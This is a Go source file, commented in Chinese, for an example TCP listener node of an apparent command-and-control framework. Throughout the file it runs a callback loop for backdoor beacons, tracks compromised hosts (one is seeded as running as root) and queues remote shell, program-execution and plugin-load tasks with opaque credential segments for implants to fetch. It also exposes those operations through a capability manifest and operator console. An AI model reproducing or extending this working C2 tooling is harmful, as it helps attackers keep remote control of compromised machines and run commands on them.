// Command listener-tcp 是一个用 SDK 造的 tcp 协议监听器节点示例。
//
// 它实现了九个必需方法（主机台账与任务队列），并带一个**示例私有的后门回连
// 接入循环**（见下方 startTCPIngress）：与 examples/beacon-tcp 成对运行，
// 演示「beacon + 监听器成对开发、平台能力即插即用」的完整路径。
// 回连协议是行分隔 JSON（hello / poll / result）——**示例私有协议，不是平台
// 契约**；beacon 侧对接规范见 spec/beacon-development.md。
//
// 本示例特意演示监听器插件加载（0xA8）的**不透明中转**：
//
//   - SendCommand 不解析 content，原样入队；
//   - 任务标识稳定、可查询；
//   - 能力清单如实声明 plugin.load；
//   - GetTaskResults 返回脱敏摘要，不回显凭据。
//
// 同时演示节点控制台（ConsoleProvider 可选能力）：
//
//   - peers 命令列出内存台账里的主机——协议私有的运维命令经 ConsoleExec
//     暴露给 master 的「节点管理 → 控制台」，help 由 SDK 固定生成；
//   - 声明 workersdk.FeatureConsoleV1 特征后，master 据此显示提示徽标。
//
// 运行：go run ./examples/listener-tcp
//
// 命令行（RunCLI）支持 -c/--config、--set、--init、--regen-key：
//
//	go run ./examples/listener-tcp --init --config /tmp/xt/config.json --set rpc_listen=127.0.0.1:7970
//
// 启动横幅里的 16 位接入密钥就是操作员在 master 前端「节点管理」添加
// 本节点时要填的东西。
package main

import (
	"bufio"
	"context"
	"encoding/json"
	"fmt"
	"log"
	"net"
	"os"
	"sort"
	"strings"
	"sync"
	"sync/atomic"
	"time"

	"xuantong/sdk/beaconsdk"
	"xuantong/sdk/listenerworker"
	pb "xuantong/sdk/proto"
	"xuantong/sdk/workersdk"
)

// taskRecord 是本地任务队列的一条记录。
//
// content 保存**原始内容**，用于原样送达后门；summary 用于任务日志与
// GetTaskResults，避免把 0xA8 的凭据段回显出去。token 是下发给后门的原样
// 令牌（结果按 (host_id, token) 精确回写）；result 保存回写后的结果摘要。
type taskRecord struct {
	id        string
	typ       string
	content   string
	summary   string
	operator  string
	at        int64
	token     int64
	result    string
	hasResult bool
	delivered bool
}

// host 是一台受控主机的内存台账。
type host struct {
	info  *pb.HostInfoMsg
	tasks []*taskRecord
}

// service 是演示节点的业务实现。
type service struct {
	mu    sync.Mutex
	hosts map[string]*host
	seq   atomic.Uint64
	// lastToken 是最近一次下发的任务令牌，用于保证令牌严格递增且唯一。
	// 由 mu 保护（SendCommand 全程持锁）。
	lastToken int64
}

func newService() *service {
	return &service{hosts: map[string]*host{
		"tcp-host-1": {
			info: &pb.HostInfoMsg{
				Id: "tcp-host-1", Hostname: "demo-tcp", Username: "root",
				OsType: "linux", Cpu: "amd64", Online: true,
				CurrentProcess: "4242", SleepTime: "5",
			},
		},
	}}
}

func (s *service) ListHosts(context.Context, *pb.Empty) (*pb.HostList, error) {
	s.mu.Lock()
	defer s.mu.Unlock()
	out := make([]*pb.HostInfoMsg, 0, len(s.hosts))
	for _, h := range s.hosts {
		out = append(out, h.info)
	}
	return &pb.HostList{Hosts: out}, nil
}

func (s *service) GetHostInfo(_ context.Context, req *pb.HostIdReq) (*pb.HostInfoMsg, error) {
	s.mu.Lock()
	defer s.mu.Unlock()
	if h, ok := s.hosts[req.GetHostId()]; ok {
		return h.info, nil
	}
	return nil, nil
}

func (s *service) RemoveHost(_ context.Context, req *pb.HostIdReq) (*pb.Ack, error) {
	s.mu.Lock()
	defer s.mu.Unlock()
	if _, ok := s.hosts[req.GetHostId()]; !ok {
		return &pb.Ack{Ok: false, Message: "主机不存在"}, nil
	}
	delete(s.hosts, req.GetHostId())
	return &pb.Ack{Ok: true}, nil
}

func (s *service) SetHostRemark(_ context.Context, req *pb.SetHostRemarkReq) (*pb.Ack, error) {
	s.mu.Lock()
	defer s.mu.Unlock()
	h, ok := s.hosts[req.GetHostId()]
	if !ok {
		return &pb.Ack{Ok: false, Message: "主机不存在"}, nil
	}
	h.info.Remark = req.GetRemark()
	return &pb.Ack{Ok: true}, nil
}

// SendCommand 把任务原样入队。
//
// 注意：这里**不解析** req.Content。0xA8 的凭据段、分隔符、BOF 参数都属于
// master 与后门的契约，监听器只做搬运（见 spec/listener-plugin-loading.md）。
// token 是回写结果用的唯一令牌（纳秒时间戳），后门原样回带。
func (s *service) SendCommand(_ context.Context, req *pb.SendCommandReq) (*pb.Ack, error) {
	s.mu.Lock()
	defer s.mu.Unlock()
	h, ok := s.hosts[req.GetHostId()]
	if !ok {
		return &pb.Ack{Ok: false, Message: "主机不存在"}, nil
	}
	id := fmt.Sprintf("task-%d", s.seq.Add(1))
	summary := req.GetType() + " 任务已入队"
	if listenerworker.IsPluginLoadTask(req.GetType()) {
		summary = "0xA8 插件加载任务已入队（内容原样保存，参数段不回显）"
	}
	token := s.nextToken()
	h.tasks = append(h.tasks, &taskRecord{
		id: id, typ: req.GetType(), content: req.GetContent(),
		summary: summary, operator: req.GetOperator(), at: time.Now().Unix(), token: token,
	})
	return &pb.Ack{Ok: true, TaskId: id}, nil
}

// HostCommands 实现可选接口 HostCommandProvider：主机后门指令集。
//
// shell / execute 映射到示例后门认识的 0xA1 / 0xB2；peers 演示一条纯本地
// 输出指令（不产生任务）。
func (s *service) HostCommands() []workersdk.HostCommand {
	return []workersdk.HostCommand{
		{
			Name:    workersdk.HostCmdShell,
			Summary: "在目标系统 shell 中执行命令（0xA1）",
			Usage:   "shell <命令>",
			RawArgs: true,
			Run: func(_ context.Context, req workersdk.HostCommandRequest) (workersdk.HostCommandResult, error) {
				return workersdk.HostCommandResult{Task: &workersdk.HostTask{Type: "0xA1", Content: req.Raw}}, nil
			},
		},
		{
			Name:    workersdk.HostCmdExecute,
			Summary: "直接执行程序（0xB2）",
			Usage:   "execute <路径> [参数...]",
			Run: func(_ context.Context, req workersdk.HostCommandRequest) (workersdk.HostCommandResult, error) {
				return workersdk.HostCommandResult{Task: &workersdk.HostTask{
					Type: "0xB2", Content: req.Args[0] + "|" + strings.Join(req.Args[1:], " "),
				}}, nil
			},
		},
		{
			Name:    "peers",
			Summary: "列出本节点内存台账里的主机",
			Usage:   "peers",
			Run: func(context.Context, workersdk.HostCommandRequest) (workersdk.HostCommandResult, error) {
				s.mu.Lock()
				defer s.mu.Unlock()
				ids := make([]string, 0, len(s.hosts))
				for id, h := range s.hosts {
					state := "offline"
					if h.info.GetOnline() {
						state = "online"
					}
					ids = append(ids, fmt.Sprintf("%s  %s  %s", id, h.info.GetHostname(), state))
				}
				sort.Strings(ids)
				if len(ids) == 0 {
					return workersdk.HostCommandResult{Output: "台账为空"}, nil
				}
				return workersdk.HostCommandResult{Output: strings.Join(ids, "\n")}, nil
			},
		},
	}
}

// nextToken 生成严格递增的唯一任务令牌。
//
// 不能直接用 time.Now().UnixNano()：Windows（以及部分虚拟化环境）的时钟
// 分辨率可能粗到同批 SendCommand 拿到完全相同的纳秒值。令牌重复会让后门
// 按 (host_id, token) 回写结果时落到同一条任务上——先回的结果被后回的结果
// 覆盖，另一条任务永远停在「排队中」。调用方必须持 s.mu。
func (s *service) nextToken() int64 {
	token := time.Now().UnixNano()
	if token <= s.lastToken {
		token = s.lastToken + 1
	}
	s.lastToken = token
	return token
}

// GetTaskResults 返回任务结果。未接入真实后门时 result 为排队状态。
func (s *service) GetTaskResults(_ context.Context, req *pb.TaskQueryReq) (*pb.TaskResultList, error) {
	s.mu.Lock()
	defer s.mu.Unlock()
	h, ok := s.hosts[req.GetHostId()]
	if !ok {
		return &pb.TaskResultList{}, nil
	}
	items := make([]*pb.TaskResult, 0, len(h.tasks))
	for _, t := range h.tasks {
		if req.GetTaskId() != "" && t.id != req.GetTaskId() {
			continue
		}
		if req.GetType() != "" && t.typ != req.GetType() {
			continue
		}
		if req.GetTimeFrom() > 0 && t.at < req.GetTimeFrom() {
			continue
		}
		if req.GetTimeTo() > 0 && t.at > req.GetTimeTo() {
			continue
		}
		result := "排队中：等待后门取走"
		if t.hasResult {
			result = t.result
		}
		items = append(items, &pb.TaskResult{
			Id: t.id, Type: t.typ, Content: t.summary, Result: result,
			Time: t.at, Username: t.operator,
		})
	}
	sort.Slice(items, func(i, j int) bool {
		if items[i].Time != items[j].Time {
			return items[i].Time > items[j].Time
		}
		return items[i].Id > items[j].Id
	})
	if req.GetOffset() > 0 {
		if int(req.GetOffset()) >= len(items) {
			items = nil
		} else {
			items = items[req.GetOffset():]
		}
	}
	if req.GetLimit() > 0 && int(req.GetLimit()) < len(items) {
		items = items[:req.GetLimit()]
	}
	return &pb.TaskResultList{Results: items}, nil
}

func (s *service) ClearTaskResults(_ context.Context, req *pb.HostIdReq) (*pb.Ack, error) {
	s.mu.Lock()
	defer s.mu.Unlock()
	if h, ok := s.hosts[req.GetHostId()]; ok {
		h.tasks = nil
	}
	return &pb.Ack{Ok: true}, nil
}

func (s *service) GetFileDir(_ context.Context, req *pb.HostDirReq) (*pb.HostDirRsp, error) {
	// 没有目录缓存时返回业务失败，不伪造空目录。
	return &pb.HostDirRsp{Ok: false, Path: req.GetPath()}, nil
}

func (s *service) ModConfig(_ context.Context, req *pb.ModConfigReq) (*pb.Ack, error) {
	if req.GetPublicAddr() == "" {
		return &pb.Ack{Ok: false, Message: "public_addr 不能为空"}, nil
	}
	return &pb.Ack{Ok: true}, nil
}

// ConsoleCommands 实现可选接口 ConsoleProvider：节点控制台的自定义命令集。
//
// help 是 SDK 固定保留命令（自动列出 peers），这里只注册自己的命令。
func (s *service) ConsoleCommands() []workersdk.ConsoleCommand {
	return []workersdk.ConsoleCommand{
		{
			Name:    "peers",
			Summary: "列出内存台账里的主机（id / 主机名 / 在线状态）",
			Usage:   "peers [--all]（默认只列在线）",
			Run: func(_ context.Context, args []string) (string, error) {
				showAll := len(args) > 0 && args[0] == "--all"
				s.mu.Lock()
				defer s.mu.Unlock()
				var b strings.Builder
				fmt.Fprintf(&b, "%-16s %-16s %-6s %s\n", "ID", "HOSTNAME", "ONLINE", "TASKS")
				count := 0
				for _, id := range sortedHostIDs(s.hosts) {
					h := s.hosts[id]
					if !showAll && !h.info.GetOnline() {
						continue
					}
					fmt.Fprintf(&b, "%-16s %-16s %-6t %d\n", h.info.GetId(), h.info.GetHostname(), h.info.GetOnline(), len(h.tasks))
					count++
				}
				fmt.Fprintf(&b, "（共 %d 台%s）\n", count, map[bool]string{true: "，含离线", false: ""}[showAll])
				return b.String(), nil
			},
		},
	}
}

func sortedHostIDs(hosts map[string]*host) []string {
	ids := make([]string, 0, len(hosts))
	for id := range hosts {
		ids = append(ids, id)
	}
	sort.Strings(ids)
	return ids
}

// ---------------- 示例私有的后门回连接入循环 ----------------
//
// 协议是行分隔 JSON（每行一个对象），**示例私有协议，不是平台契约**：
//
//	beacon → {"kind":"hello","host":{…beaconsdk.HostInfo 字段…}}   上线/刷新
//	beacon → {"kind":"poll"}                                       领取一条任务
//	 node  → {"kind":"task","task":{"id","type","time","task_content"}} 或 {"kind":"none"}
//	beacon → {"kind":"result","result":{"id","time","result","sleep"}}  回报结果
//	 node  → {"kind":"ok"}
//
// 成对示例见 examples/beacon-tcp；beacon 侧对接规范见 spec/beacon-development.md。

// ingressAddr 是后门回连监听地址。
const ingressAddr = "127.0.0.1:27901"

// wireIn / wireOut 是线协议的信封。
type wireIn struct {
	Kind   string             `json:"kind"`
	Host   beaconsdk.HostInfo `json:"host,omitempty"`
	Result beaconsdk.Result   `json:"result,omitempty"`
}
type wireOut struct {
	Kind    string          `json:"kind"`
	Task    *beaconsdk.Task `json:"task,omitempty"`
	Message string          `json:"message,omitempty"`
}

// startTCPIngress 起后门回连监听并逐连接处理。
func startTCPIngress(s *service, addr string) {
	ln, err := net.Listen("tcp", addr)
	if err != nil {
		log.Fatalf("后门回连监听失败（%s）：%v", addr, err)
	}
	log.Printf("后门回连接入监听：%s（示例私有协议，与 examples/beacon-tcp 配对）", addr)
	for {
		conn, err := ln.Accept()
		if err != nil {
			log.Printf("接受后门连接失败：%v", err)
			continue
		}
		go s.serveBeacon(conn)
	}
}

// serveBeacon 处理一条后门连接：hello 登记主机、poll 送任务、result 回写；
// 连接断开只标记离线，主机记录保留（离线历史）。
func (s *service) serveBeacon(conn net.Conn) {
	defer conn.Close()
	scanner := bufio.NewScanner(conn)
	scanner.Buffer(make([]byte, 0, 1024*1024), 1024*1024)
	enc := json.NewEncoder(conn)

	hostID := ""
	markOffline := func() {
		if hostID == "" {
			return
		}
		s.mu.Lock()
		if h, ok := s.hosts[hostID]; ok {
			h.info.Online = false
		}
		s.mu.Unlock()
	}
	defer markOffline()

	for scanner.Scan() {
		var in wireIn
		if err := json.Unmarshal(scanner.Bytes(), &in); err != nil {
			_ = enc.Encode(wireOut{Kind: "err", Message: "bad frame"})
			return
		}
		switch in.Kind {
		case "hello":
			s.mu.Lock()
			h := s.hosts[in.Host.BeaconId]
			if h == nil {
				h = &host{info: &pb.HostInfoMsg{}}
				s.hosts[in.Host.BeaconId] = h
			}
			mapHostInfo(h.info, &in.Host)
			h.info.Online = true
			s.mu.Unlock()
			hostID = in.Host.BeaconId
			_ = enc.Encode(wireOut{Kind: "ok"})
		case "poll":
			task := s.takeNextTask(hostID)
			if task == nil {
				_ = enc.Encode(wireOut{Kind: "none"})
				continue
			}
			_ = enc.Encode(wireOut{Kind: "task", Task: task})
		case "result":
			s.writeResult(hostID, in.Result)
			_ = enc.Encode(wireOut{Kind: "ok"})
		default:
			_ = enc.Encode(wireOut{Kind: "err", Message: "unknown kind"})
		}
	}
}

// takeNextTask 按入队顺序取一条尚未送达的任务（含 token，供结果回写关联）。
// 0x001 / 0xA2 等空内容任务照样送达——按 delivered 标记推进，不看内容是否为空。
func (s *service) takeNextTask(hostID string) *beaconsdk.Task {
	s.mu.Lock()
	defer s.mu.Unlock()
	h, ok := s.hosts[hostID]
	if !ok {
		return nil
	}
	for _, t := range h.tasks {
		if t.token != 0 && !t.delivered {
			t.delivered = true
			return &beaconsdk.Task{ID: t.id, Type: beaconsdk.TaskType(t.typ), Time: t.token, Content: t.content}
		}
	}
	return nil
}

// writeResult 按 (host_id, token) 精确回写结果；顺带刷新 sleep 展示。
func (s *service) writeResult(hostID string, r beaconsdk.Result) {
	s.mu.Lock()
	defer s.mu.Unlock()
	h, ok := s.hosts[hostID]
	if !ok {
		return
	}
	for _, t := range h.tasks {
		if t.token == r.Time && r.Time != 0 {
			t.result = r.Result
			t.hasResult = true
			return
		}
	}
}

// mapHostInfo 把 beacon 上报的 HostInfo 翻译成 HostInfoMsg（caps 原样透传 master）。
func mapHostInfo(dst *pb.HostInfoMsg, src *beaconsdk.HostInfo) {
	dst.Id = src.BeaconId
	dst.Hostname = src.Hostname
	dst.Username = src.Username
	dst.OsVersion = src.OsVersion
	dst.OsType = src.OsType
	dst.Cpu = src.Cpu
	dst.LocalIp = src.LocalIp
	dst.RemoteIp = src.RemoteIp
	dst.CodeType = src.CodeType
	dst.SleepTime = src.SleepTime
	dst.AliveTime = src.AliveTime
	if src.Remark != "" {
		dst.Remark = src.Remark
	}
	dst.CurrentProcess = src.Current_Process
	dst.Caps = src.Caps
	// jitter_percent 不在 HostInfoMsg 里（监听器本地消费，用于推导在线窗口）。
}

func main() {
	// 后门回连接入循环（示例私有协议，与 examples/beacon-tcp 配对）。
	// 可用环境变量改监听地址：XT_EXAMPLE_INGRESS=127.0.0.1:27901
	svc := newService()
	ingress := os.Getenv("XT_EXAMPLE_INGRESS")
	if ingress == "" {
		ingress = ingressAddr
	}
	go startTCPIngress(svc, ingress)

	// 能力清单是「整体采用」：这里只声明本示例通道真正支持的操作。
	// 没有声明 implant.menu / implant.generate，因为示例不实现 Builder；
	// 没有声明 host.inject / host.proc.*，因为示例后门不支持这些任务。
	capability := &workersdk.CapabilityManifest{
		Schema: workersdk.CapabilitySchema,
		Worker: workersdk.CapabilityWorker{Kind: workersdk.CapKindListener, Spec: "tcp/v1"},
		Operations: []workersdk.CapabilityOperation{
			{
				ID: "host.cmd", Title: "执行 shell 命令",
				Description: "在受控主机执行 shell 命令（0xA1）。",
				Category:    "主机管理", Risk: workersdk.RiskNormal,
				Params: workersdk.CapabilityParamSchema{Type: "object"},
			},
			{
				ID: "host.command", Title: "执行主机后门指令",
				Description: "把整行后门指令（shell / execute / help / peers）交给监听器解析并翻译成任务。",
				Category:    "主机管理", Risk: workersdk.RiskNormal,
				Params: workersdk.CapabilityParamSchema{
					Type: "object",
					Properties: map[string]workersdk.CapabilityParamProperty{
						"host_id": {Type: "string", Description: "主机标识"},
						"command": {Type: "string", Description: "整行后门指令"},
					},
					Required: []string{"host_id", "command"},
				},
			},
			{
				ID: "host.command.help", Title: "列出主机后门指令",
				Description: "返回当前监听器支持的主机后门指令列表。",
				Category:    "主机管理", Risk: workersdk.RiskSafe,
				Params: workersdk.CapabilityParamSchema{
					Type: "object",
					Properties: map[string]workersdk.CapabilityParamProperty{
						"host_id": {Type: "string", Description: "主机标识"},
					},
					Required: []string{"host_id"},
				},
			},
			{
				ID: "plugin.load", Title: "加载插件",
				Description: "让指定在线主机加载插件（0xA8）；监听器只做不透明中转。",
				Category:    "插件管理", Risk: workersdk.RiskNormal,
				Params: workersdk.CapabilityParamSchema{
					Type: "object",
					Properties: map[string]workersdk.CapabilityParamProperty{
						"host_id":   {Type: "string", Description: "主机标识"},
						"plugin_id": {Type: "string", Description: "插件元数据 id"},
					},
					Required: []string{"host_id", "plugin_id"},
				},
			},
		},
	}

	err := listenerworker.RunCLI(context.Background(), svc, listenerworker.Options{
		Name:       "demo-tcp-listener",
		Protocol:   "tcp/v1",
		PublicAddr: "127.0.0.1:27900",
		ExtraMeta:  map[string]any{"transport": "raw-tcp", "port": 4444},
		Capability: capability,
		// 实现了 ConsoleProvider / HostCommandProvider 就必须声明对应特征
		// （启动期一致性校验）：master 据此在节点列表显示提示徽标。
		Features: []string{workersdk.FeatureConsoleV1, workersdk.FeatureHostCommandV1},
	})
	if err != nil {
		log.Fatalln(err)
	}
}
